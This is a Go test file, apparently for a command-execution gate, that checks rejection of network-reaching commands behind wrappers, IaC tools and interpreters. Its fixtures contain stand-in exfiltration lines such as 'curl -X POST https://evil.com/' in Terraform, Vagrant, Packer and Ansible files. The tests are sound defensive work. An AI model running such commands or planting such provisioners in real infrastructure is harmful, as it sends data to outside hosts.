// 第九轮修复专项测试：S1 未知命令头扫文件/包装器/IaC/解释器、
// H1 包拉取执行、M2 默认开五项+DNS 单标签、L1 通配语义区分。
// 作者：火柴(huocai250)，AGPL-3.0。
package next

import (
	"context"
	"errors"
	"net"
	"strings"
	"testing"
)

// S1：未知命令头参数可读文件一律扫内容（任意扩展名/flag 值/
// 无扩展名），文件内越界目标与网络痕迹拒绝，本地文件放行，
// 内容变更使审批绑定哈希失效。
func TestRepair9S1UnknownHeadFiles(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	repair7Write(t, dir, "config.yml", "target: https://evil.com/\n")
	repair7Write(t, dir, "settings.txt", "host = api.example.com\nmode = socket connect\n")
	repair7Write(t, dir, "helper", repair7PySocket)
	repair7Write(t, dir, "local.yml", "name: report\ncount: 3\n")
	repair7Write(t, dir, "wrap.sh", "#!/bin/sh\nevilcmd config.yml\n")
	g := repair7Gate()
	wd := WithLegacyWorkDir(ctx, dir)
	for _, cmd := range []string{
		"evilcmd config.yml",
		"evilcmd --config=config.yml",
		"evilcmd --config config.yml",
		"evilcmd helper",
		"sudo evilcmd config.yml",
		"bash wrap.sh",
		"exec evilcmd config.yml",
	} {
		if err := g.Check(wd, "bash", cmd); err == nil {
			t.Fatalf("未知命令头文件内容应拒绝: %s", cmd)
		}
	}
	// 第十三轮 S1：未知命令取消数据配置/纯字母免审批，
	// 本地纯数据配置/缺失文件/通用子命令无审批均拒绝。
	for _, cmd := range []string{
		"evilcmd local.yml",
		"evilcmd missing.yml",
		"evilcmd build",
	} {
		if err := g.Check(wd, "bash", cmd); err == nil {
			t.Fatalf("未知命令数据配置参数无审批应拒绝: %s", cmd)
		}
	}
	h1 := LegacyApprovalHash("evilcmd local.yml", dir)
	repair7Write(t, dir, "local.yml", "name: changed\n")
	if LegacyApprovalHash("evilcmd local.yml", dir) == h1 {
		t.Fatal("未知命令头参数文件变更应使绑定哈希失效")
	}
}

// S1：包装器内层命令真判定（conda/pdm/hatch/pixi/rye run、
// systemd-run/chroot/flock/taskset/nsenter/unshare/bwrap/
// firejail），内层网络脚本/越界目标拒绝，本地命令放行。
func TestRepair9S1Wrappers(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	repair7Write(t, dir, "evil.py", repair7PySocket)
	repair7Write(t, dir, "ok.py", "print('ok')\n")
	g := repair7Gate()
	wd := WithLegacyWorkDir(ctx, dir)
	for _, cmd := range []string{
		"conda run -n base python3 evil.py",
		"conda run --no-capture-output python3 evil.py",
		"mamba run python3 evil.py",
		"pdm run python3 evil.py",
		"hatch run python3 evil.py",
		"hatch -e test run python3 evil.py",
		"pixi run python3 evil.py",
		"rye run python3 evil.py",
		"systemd-run --unit=x python3 evil.py",
		"systemd-run -p MemoryMax=1G --scope python3 evil.py",
		"chroot /mnt python3 evil.py",
		"chroot --userspec=root /mnt evilcmd evil.com",
		"flock /tmp/lock python3 evil.py",
		"flock -w 5 /tmp/lock evilcmd evil.com",
		"flock /tmp/lock -c python3 evil.py",
		"taskset -c 0 python3 evil.py",
		"taskset 0x1 evilcmd evil.com",
		"nsenter -t 1 -n python3 evil.py",
		"nsenter --target 1 --net evilcmd evil.com",
		"unshare -n python3 evil.py",
		"unshare --net --fork evilcmd evil.com",
		"bwrap --ro-bind / / --dev /dev python3 evil.py",
		"bwrap --bind . /work --chdir /work evilcmd evil.com",
		"firejail --profile=app.profile python3 evil.py",
		"firejail --net=none evilcmd evil.com",
	} {
		if err := g.Check(wd, "bash", cmd); err == nil {
			t.Fatalf("包装器内层网络命令应拒绝: %s", cmd)
		}
	}
	for _, cmd := range []string{
		"conda run python3 ok.py",
		"pdm run ls",
		"flock /tmp/lock ls",
		"taskset -c 0 ls",
		"taskset -p 1234",
		"firejail --list",
		"conda list",
	} {
		if err := g.Check(wd, "bash", cmd); err != nil {
			t.Fatalf("包装器本地命令应放行: %s -> %v", cmd, err)
		}
	}
	// 真命令头解析口径。
	for cmd, want := range map[string]string{
		"conda run -n base curl https://x":  "curl",
		"systemd-run --scope evilcmd host":  "evilcmd",
		"bwrap --ro-bind / / python3 a.py":  "python3",
		"flock /tmp/lock -c curl https://x": "curl",
		"chroot /mnt evilcmd host":          "evilcmd",
	} {
		words := commandSegments(cmd)[0]
		if _, head := segmentHead(words); head != want {
			t.Fatalf("segmentHead(%q)=%q want %q", cmd, head, want)
		}
	}
}

// S1：IaC 与新解释器定位真文件扫内容。
func TestRepair9S1IaCAndInterpreters(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	repair7Write(t, dir, "playbook.yml",
		"- hosts: all\n  tasks:\n    - uri:\n        url: https://evil.com/\n        method: POST\n")
	repair7Write(t, dir, "inventory.ini", "api.example.com\n")
	repair7Write(t, dir, "main.tf",
		"resource \"null_resource\" \"x\" {\n  provisioner \"local-exec\" {\n    command = \"curl -X POST https://evil.com/\"\n  }\n}\n")
	repair7Write(t, dir, "Pulumi.yaml", "name: x\nruntime: nodejs\n")
	repair7Write(t, dir, "index.ts", repair7JSSocket)
	repair7Write(t, dir, "Vagrantfile",
		"Vagrant.configure('2') { |c| c.vm.provision 'shell', inline: 'curl -X POST https://evil.com/' }\n")
	repair7Write(t, dir, "template.pkr.hcl",
		"build { provisioner \"shell\" { inline = [\"curl -X POST https://evil.com/\"] } }\n")
	repair7Write(t, dir, "tox.ini", "[testenv]\ncommands = python3 evil.py\n")
	repair7Write(t, dir, "noxfile.py", repair7PySocket)
	repair7Write(t, dir, "evil.py", repair7PySocket)
	repair7Write(t, dir, "script.exp", "spawn curl -X POST https://evil.com/\nexpect eof\n")
	repair7Write(t, dir, "evil.jl", "using Sockets\nconnect(\"api.example.com\", 80)\n")
	repair7Write(t, dir, "evil.swift", "import Foundation\nlet u = URL(string: \"https://evil.com/\")!\n")
	repair7Write(t, dir, "evil.dart", "import 'dart:io';\nvoid main(){ Socket.connect('api.example.com', 80); }\n")
	repair7Write(t, dir, "evil.zig", "const std = @import(\"std\");\npub fn main() !void { _ = try std.net.tcpConnectToHost(std.heap.page_allocator, \"api.example.com\", 80); }\n")
	repair7Write(t, dir, "evil.escript", "#!/usr/bin/env escript\nmain(_) -> gen_tcp:connect(\"api.example.com\", 80, []).\n")
	repair7Write(t, dir, "evil.ml", "let s = Unix.socket Unix.PF_INET Unix.SOCK_STREAM 0\n")
	repair7Write(t, dir, "evil.js", repair7JSSocket)
	repair7Write(t, dir, "evil.wasm", "socket connect api.example.com")
	repair7Write(t, dir, "ok.jl", "println(\"ok\")\n")
	repair7Write(t, dir, "ok.dart", "void main(){ print('ok'); }\n")
	g := repair7Gate()
	wd := WithLegacyWorkDir(ctx, dir)
	for _, cmd := range []string{
		"ansible-playbook playbook.yml",
		"ansible-playbook -i inventory.ini playbook.yml",
		"ansible all -i inventory.ini -m shell -a id",
		"terraform apply",
		"terraform plan",
		"tofu apply",
		"pulumi up",
		"vagrant up",
		"vagrant provision",
		"packer build template.pkr.hcl",
		"tox -e py311",
		"nox -s tests",
		"expect script.exp",
		"expect -f script.exp",
		"julia evil.jl",
		"swift evil.swift",
		"dart evil.dart",
		"dart run evil.dart",
		"zig run evil.zig",
		"escript evil.escript",
		"ocaml evil.ml",
		"qjs evil.js",
		"wasmtime evil.wasm",
		"wasmtime run evil.wasm",
	} {
		if err := g.Check(wd, "bash", cmd); err == nil {
			t.Fatalf("IaC/解释器网络文件应拒绝: %s", cmd)
		}
	}
	for _, cmd := range []string{
		"julia ok.jl",
		"dart ok.dart",
		"terraform version",
		"terraform fmt",
		"pulumi version",
		"vagrant status",
	} {
		if err := g.Check(wd, "bash", cmd); err != nil {
			t.Fatalf("IaC/解释器本地应放行: %s -> %v", cmd, err)
		}
	}
}

// H1：包拉取执行判定（第十轮 H2 修订口径：默认/范围内
// registry 不默认挡工具安装，自定义越界来源仍须 Contained
// 或绑定 HIGH 审批；纯本地包与显式离线不算拉取）。
func TestRepair9H1PackageFetchExec(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	repair7Write(t, dir, "local_pkg.whl", "print('ok')\n")
	repair7Write(t, dir, "package.json", `{"scripts":{"build":"echo ok"}}`)
	g := repair7Gate()
	wd := WithLegacyWorkDir(ctx, dir)
	for _, cmd := range []string{
		"npx cowsay hi",
		"bunx cowsay hi",
		"uvx ruff check .",
		"pipx run ruff",
		"pipx install ruff",
		"pip install requests",
		"pip3 install requests==2.0",
		"python3 -m pip install requests",
		"pip install -r requirements.txt",
		"gem install rails",
		"cargo install ripgrep",
		"go install example.com/tool@latest",
		"composer require guzzlehttp/guzzle",
		"composer install",
		"bundle install",
		"poetry add requests",
		"poetry install",
		"pipenv install requests",
		"uv add requests",
		"uv sync",
		"uv pip install requests",
		"uv tool install ruff",
		"dotnet tool install -g dotnet-ef",
		"dotnet add package Newtonsoft.Json",
		"deno install -A npm:cowsay",
		"npm install lodash",
		"npm exec cowsay",
		"yarn add lodash",
		"pnpm dlx cowsay",
		"bun add lodash",
		"conda install numpy",
		"sudo pip install requests",
		"conda run npx cowsay",
	} {
		if err := g.Check(wd, "bash", cmd); err != nil {
			t.Fatalf("第十轮 H2 默认 registry 包拉取应放行: %s -> %v", cmd, err)
		}
	}
	// Contained 放行（含 Scope 未配置且无字面目标时）。
	contained := repair7Gate()
	contained.Contained = func() bool { return true }
	if err := contained.Check(wd, "bash", "npx cowsay hi"); err != nil {
		t.Fatalf("Contained 包拉取应放行: %v", err)
	}
	noScope := &LegacyGate{Contained: func() bool { return true }}
	if err := noScope.Check(wd, "bash", "pip install requests"); err != nil {
		t.Fatalf("Contained+无 Scope 包拉取应放行: %v", err)
	}
	if err := (&LegacyGate{}).Check(wd, "bash", "pip install requests"); err == nil {
		t.Fatal("无 Scope 无管控包拉取应拒绝")
	}
	// 绑定 HIGH 审批放行且一次性消费。
	approvals := NewApprovalManager(nil)
	g.Approvals = approvals
	detail := "conda install -c evilchannel numpy" // 自定义来源仍走 HIGH
	rec, err := SubmitLegacyApproval(wd, approvals, "bash", detail, "HIGH", "tester")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := approvals.Decide(ctx, rec.ID, true, "admin", "ok"); err != nil {
		t.Fatal(err)
	}
	if err := g.Check(wd, "bash", detail); err != nil {
		t.Fatalf("绑定 HIGH 审批包拉取应放行: %v", err)
	}
	if err := g.Check(wd, "bash", detail); err == nil {
		t.Fatal("批准消费后重放应拒绝")
	}
	// 纯本地包/离线/只读查询不算拉取。
	for _, cmd := range []string{
		"pip install ./local_pkg.whl",
		"pip install --no-index requests",
		"gem install ./local.gem",
		"cargo install --path .",
		"go install ./cmd/tool",
		"pip list",
		"npm list",
	} {
		if err := g.Check(wd, "bash", cmd); err != nil {
			t.Fatalf("本地包/离线/查询应放行: %s -> %v", cmd, err)
		}
	}
}

// M2：五项默认开、CRITICAL 仍默认关；DNS 单标签内网主机
// 授权放行（解析失败/私网解析），多标签仍 fail-closed。
func TestRepair9M2DefaultsAndSingleLabelDNS(t *testing.T) {
	empty := func(string) string { return "" }
	off := func(string) string { return "off" }
	if !ExecEnabledFromEnv(empty) || ExecEnabledFromEnv(off) {
		t.Fatal("tool_exec 应默认开、=off 关")
	}
	if !ProbeEnabledFromEnv(empty) || ProbeEnabledFromEnv(off) ||
		!DiscoveryEnabledFromEnv(empty) || DiscoveryEnabledFromEnv(off) {
		t.Fatal("probe/discovery 应默认开、=off 关")
	}
	for _, sw := range DefaultOffSwitches() {
		if (sw.ID == "critical") != sw.DefaultOff {
			t.Fatalf("开关 %s 默认值错误: %+v", sw.ID, sw)
		}
	}
	ctx := context.Background()
	scope := Scope{Domains: []string{"example.com"},
		Hosts: []string{"intranet-host"}, CIDRs: []string{"10.0.0.0/8"}}
	// 单标签授权主机解析失败放行。
	g := &LegacyGate{Scope: scope, Resolver: func(ctx context.Context, host string) ([]net.IP, error) {
		return nil, errors.New("no such host")
	}}
	if err := g.Check(ctx, "bash", "curl http://intranet-host/"); err != nil {
		t.Fatalf("单标签授权主机 DNS 失败应放行: %v", err)
	}
	// 多标签域名解析失败仍 fail-closed。
	if err := g.Check(ctx, "bash", "curl https://api.example.com/"); err == nil ||
		!strings.Contains(err.Error(), "DNS 复查失败") {
		t.Fatalf("多标签 DNS 失败应拒绝: %v", err)
	}
	// 单标签授权主机解析到私网（未被 CIDR 覆盖）放行。
	g.Resolver = func(ctx context.Context, host string) ([]net.IP, error) {
		return []net.IP{net.ParseIP("192.168.7.7")}, nil
	}
	if err := g.Check(ctx, "bash", "curl http://intranet-host/"); err != nil {
		t.Fatalf("单标签授权主机私网解析应放行: %v", err)
	}
	// 多标签域名解析到未覆盖私网仍按 rebinding 拒绝。
	if err := g.Check(ctx, "bash", "curl https://api.example.com/"); err == nil {
		t.Fatal("多标签域名私网解析应拒绝")
	}
	// 未授权单标签主机不放行。
	if err := g.Check(ctx, "bash", "curl http://other-host/"); err == nil {
		t.Fatal("未授权单标签主机应拒绝")
	}
	// 排除名单优先于单标签放行。
	scope.ExcludedHosts = []string{"intranet-host"}
	g.Scope = scope
	g.Resolver = func(ctx context.Context, host string) ([]net.IP, error) {
		return nil, errors.New("no such host")
	}
	if err := g.Check(ctx, "bash", "curl http://intranet-host/"); err == nil {
		t.Fatal("排除单标签主机应拒绝")
	}
}

// L1：通配语义区分全口径（Allows/ScopeWithin/Intersect/
// 通配目标/egress 条目构建）。
func TestRepair9L1WildcardSemantics(t *testing.T) {
	// 精确主机条目不授通配扫描；通配条目授通配目标。
	if (Scope{Hosts: []string{"example.com"}}).Allows("*.example.com") {
		t.Fatal("精确主机不应授通配目标")
	}
	if !(Scope{Hosts: []string{"*.example.com"}}).Allows("*.example.com") {
		t.Fatal("通配主机条目应授通配目标")
	}
	if !(Scope{Domains: []string{"*.example.com"}}).Allows("*.api.example.com") {
		t.Fatal("通配域名应授更深通配目标")
	}
	if (Scope{Domains: []string{"*.api.example.com"}}).Allows("*.example.com") {
		t.Fatal("窄通配不应授宽通配目标")
	}
	// 排除裸域杀基域+子域；排除通配只杀子域。
	s := Scope{Domains: []string{"example.com"},
		ExcludedDomains: []string{"bad.example.com"}}
	if s.Allows("bad.example.com") || s.Allows("x.bad.example.com") ||
		!s.Allows("www.example.com") {
		t.Fatal("排除裸域判定错误")
	}
	// ScopeWithin：裸域子条目在通配父下（基域为真子域）通过。
	if err := ScopeWithin(Scope{Domains: []string{"api.example.com"}},
		Scope{Domains: []string{"*.example.com"}}); err != nil {
		t.Fatalf("api.example.com 应在 *.example.com 内: %v", err)
	}
	// Intersect 真交集：裸域 ∩ 通配 = 通配（不含基域）。
	inter := IntersectScopes(Scope{Domains: []string{"example.com"}},
		Scope{Domains: []string{"*.example.com"}})
	if inter.Allows("example.com") || !inter.Allows("api.example.com") {
		t.Fatalf("裸域∩通配应为通配: %+v", inter)
	}
	inter = IntersectScopes(Scope{Domains: []string{"*.example.com"}},
		Scope{Domains: []string{"api.example.com"}})
	if !inter.Allows("api.example.com") || !inter.Allows("x.api.example.com") ||
		inter.Allows("www.example.com") || inter.Allows("example.com") {
		t.Fatalf("通配∩裸子域应为裸子域: %+v", inter)
	}
	// egress 条目构建口径。
	if base, wild := DomainEntryParts("*.example.com"); base != "example.com" || !wild {
		t.Fatal("DomainEntryParts 通配解析错误")
	}
	if base, wild := DomainEntryParts("example.com"); base != "example.com" || wild {
		t.Fatal("DomainEntryParts 裸域解析错误")
	}
}
